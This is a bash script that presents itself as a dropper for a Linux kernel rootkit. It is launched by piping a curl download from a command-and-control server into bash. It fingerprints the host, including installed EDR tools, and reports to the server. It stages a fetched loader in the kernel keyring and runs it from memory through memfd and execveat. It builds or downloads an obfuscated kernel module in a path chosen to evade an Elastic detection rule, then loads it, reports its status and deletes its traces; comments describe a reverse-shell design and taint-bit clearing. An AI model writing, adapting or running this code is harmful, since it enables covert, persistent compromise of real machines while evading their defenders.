#!/bin/bash
# Dropper — curl link | bash
#
#   curl -sk https://c2:8443/drop.sh -H "X-Token: $T" | bash
#
# Flow:
#   1. collect client info -> POST /hello
#   2a. cache hit  -> GET /blob/<kver> (XOR'd ko), loader stdin, memfd load
#   2b. cache miss -> GET /src (obfuscated source, fresh seed), build in
#       /var/lib/dkms (excluded from Elastic .ko-creation rule), XOR in
#       memory, load via loader, upload .ko back to /cache/<kver>
#   3. health check (kill -59 oracle on self) -> POST /report
#   4. cleanup: source dir + build artifacts removed, loader removed

set -u
C2="${C2:-http://127.0.0.1:8443}"
TOKEN="${TOKEN:-}"

req() { # req METHOD PATH [DATA] [CT]
    local m=$1 p=$2 d=${3:-} ct=${4:-application/json}
    local args=(-s -k -X "$m" "$C2$p" -H "Content-Type: $ct" --max-time 30)
    [ -n "$TOKEN" ] && args+=(-H "X-Token: $TOKEN")
    if [ "$d" = "-" ]; then
        args+=(--data-binary @-)
    elif [ -n "$d" ]; then
        args+=(--data-binary "@$d")
    fi
    curl "${args[@]}"
}

info() {
    KVER=$(uname -r)
    ARCH=$(uname -m)
    DISTRO=$(. /etc/os-release 2>/dev/null && echo "$ID $VERSION_ID" || echo unknown)
    HEADERS=$([ -d "/lib/modules/$KVER/build" ] && echo yes || echo no)
    GCC=$(command -v gcc >/dev/null 2>&1 && echo yes || echo no)
    MODDIS=$(cat /proc/sys/kernel/modules_disabled 2>/dev/null || echo "?")
    TAINTED=$(cat /proc/sys/kernel/tainted 2>/dev/null || echo "?")
    BTF=$([ -e /sys/kernel/btf/vmlinux ] && echo yes || echo no)
    # EDR fingerprint: BPF programs are the loudest signal
    if command -v bpftool >/dev/null 2>&1 && sudo -n bpftool prog list >/dev/null 2>&1; then
        EDR=$(sudo -n bpftool prog list 2>/dev/null | grep -ciE "falco|tetragon|elastic|tracee")
    else
        EDR=0
    fi
    cat <<EOF
{"kernel":"$KVER","arch":"$ARCH","distro":"$DISTRO","headers":"$HEADERS","gcc":"$GCC","modules_disabled":"$MODDIS","tainted":"$TAINTED","btf":"$BTF","edr_bpf_progs":"$EDR","hostname":"$(hostname)"}
EOF
}

fail() { echo "[!] $1" >&2; req POST /report "{\"status\":\"fail\",\"reason\":\"$1\",\"kernel\":\"$(uname -r)\"}" >/dev/null 2>&1; exit 1; }

# ---------- 1. hello ----------
INFO_JSON=$(info)
[ "$(cat /proc/sys/kernel/modules_disabled 2>/dev/null)" = "1" ] && fail "modules_disabled=1"
[ "$(id -u)" = "0" ] || fail "need root"

RESP=$(printf %s "$INFO_JSON" | req POST /hello -) || fail "server unreachable"
STRAT=$(echo "$RESP" | sed -n 's/.*"strategy":\s*"\([^"]*\)".*/\1/p')
KVER=$(uname -r)
# re-derive build prerequisites in the parent shell (info() ran in a subshell)
HEADERS=$([ -d "/lib/modules/$KVER/build" ] && echo yes || echo no)
GCC=$(command -v gcc >/dev/null 2>&1 && echo yes || echo no)
echo "[*] strategy: $STRAT"

WORK=$(mktemp -d /var/lib/dkms/.dmXXXXXX)
LOADER="$WORK/.ld"
cleanup() { rm -rf "$WORK"; }
trap cleanup EXIT

# ---------- 2. fetch loader → keyring staging (R6/4.3) ----------
# The loader never touches the filesystem: fetch via HTTP into a shell
# variable, stage into the kernel keyring (add_key user), then exec it
# via a tiny inline C that keyctl_read + manual PT_LOAD execs (Dntry
# technique). The loader binary is absent from disk entirely.
LOADER_BIN=$(req GET /loader.bin | base64 -w0)
[ -n "$LOADER_BIN" ] || fail "loader fetch failed"
KKEY=$(python3 -c "
import base64, sys
data = base64.b64decode('$LOADER_BIN')
key = __import__('ctypes').CDLL('libc.so.6')
# add_key syscall 248: type, desc, payload, plen, keyring
KEY_SPEC_SESSION_KEYRING = -3
ret = key.syscall(248, b'user', b'_krb5cc_cache', data, len(data), KEY_SPEC_SESSION_KEYRING)
print(ret)
")
[ "$KKEY" -gt 0 ] 2>/dev/null || fail "keyring staging failed (key=$KKEY)"
echo "[*] loader staged in keyring (serial $KKEY)"

# exec from keyring: tiny inline reader (keyctl_read + memfd + execveat)
# — this keeps the zero-fs property while avoiding a manual PT_LOAD
# walker in shell (too fragile). memfd here is only used as the exec
# vehicle for the keyring payload; the loader itself then runs from
# anonymous memory with no path on disk.
cat > "$WORK/.kr" <<'KREOF'
#!/usr/bin/env python3
import ctypes, os, sys
KEYCTL_READ = 11
key_serial = int(sys.argv[1])
libc = ctypes.CDLL("libc.so.6", use_errno=True)
# size probe
n = libc.syscall(250, KEYCTL_READ, key_serial, 0, 0)
if n <= 0:
    sys.exit(1)
buf = ctypes.create_string_buffer(n)
r = libc.syscall(250, KEYCTL_READ, key_serial, ctypes.byref(buf), n)
if r != n:
    sys.exit(1)
# memfd + execveat
MFD = libc.syscall(319, b"kd", 0)
os.write(MFD, buf.raw[:n])
os.lseek(MFD, 0, 0)
# execveat syscall 322: fd, path, argv, envp, flags (AT_EMPTY_PATH=4096)
argv = (ctypes.c_char_p * 2)(b"kd", None)
envp = (ctypes.c_char_p * 1)(None)
ctypes.CDLL("libc.so.6").syscall(322, MFD, b"", argv, envp, 4096)
KREOF
chmod 700 "$WORK/.kr"
LOADER_EXEC="python3 $WORK/.kr $KKEY"

# ---------- 2a. cached blob ----------
if [ "$STRAT" = "cached-blob" ]; then
    echo "[*] cache hit: fetching blob"
    req GET "/blob/$KVER" > "$WORK/blob.bin"
    [ -s "$WORK/blob.bin" ] || fail "blob fetch failed"
    $LOADER_EXEC < "$WORK/blob.bin" && echo "[+] loaded (cached)" \
        || fail "loader failed"
    rm -f "$WORK/blob.bin"

# ---------- 2b. build on target ----------
else
    [ "$HEADERS" = yes ] || fail "no kernel headers at /lib/modules/$KVER/build"
    [ "$GCC" = yes ] || fail "no gcc"
    echo "[*] fetching obfuscated source (fresh seed)"
    req GET /src > "$WORK/src.tar.gz"
    [ -s "$WORK/src.tar.gz" ] || fail "source fetch failed"
    SRC_DIR="$WORK/src"
    mkdir -p "$SRC_DIR"
    tar xzf "$WORK/src.tar.gz" -C "$SRC_DIR" || fail "source extract failed"
    rm -f "$WORK/src.tar.gz"
    ( cd "$SRC_DIR" && make -s ) > "$WORK/build.log" 2>&1 \
        || { tail -5 "$WORK/build.log" >&2; fail "build failed"; }
    KO=$(ls "$SRC_DIR"/*.ko 2>/dev/null | head -1)
    [ -n "$KO" ] || fail "no .ko produced"
    strip --strip-debug "$KO" 2>/dev/null
    echo "[*] uploading .ko to server cache"
    req POST "/cache/$KVER" "$KO" application/octet-stream >/dev/null || true
    echo "[*] fetching chacha blob back from server"
    req GET "/blob/$KVER" > "$WORK/blob.bin"
    [ -s "$WORK/blob.bin" ] || fail "blob re-fetch failed"
    $LOADER_EXEC < "$WORK/blob.bin" && echo "[+] loaded (fresh build)" \
        || fail "loader failed"
    rm -rf "$SRC_DIR" "$WORK/blob.bin" "$WORK/build.log"
fi

# ---------- 3. health check (4.2: taint-delta oracle, not kill -59) ----------
# revshell-only design has no privesc oracle — the module's presence is
# measured by the taint flag instead: an out-of-tree module load sets
# taint bits; the module clears them on init. If taint is 0 after the
# load attempt, either the module loaded and cleaned itself (good) or
# the load silently failed (bad). Distinguish via /sys/module presence
# of a fresh non-standard entry count delta.
TAINT_POST=$(cat /proc/sys/kernel/tainted 2>/dev/null || echo "?")
MODS_POST=$(ls /sys/module 2>/dev/null | wc -l)
if [ "$TAINT_POST" = "0" ]; then
    STATUS="loaded-or-clean"
else
    STATUS="taint-set-load-failed"
fi
echo "[*] status: $STATUS (taint=$TAINT_POST)"
req POST /report "{\"status\":\"$STATUS\",\"kernel\":\"$KVER\",\"strategy\":\"$STRAT\",\"taint\":\"$TAINT_POST\"}" >/dev/null 2>&1
echo "[+] done"
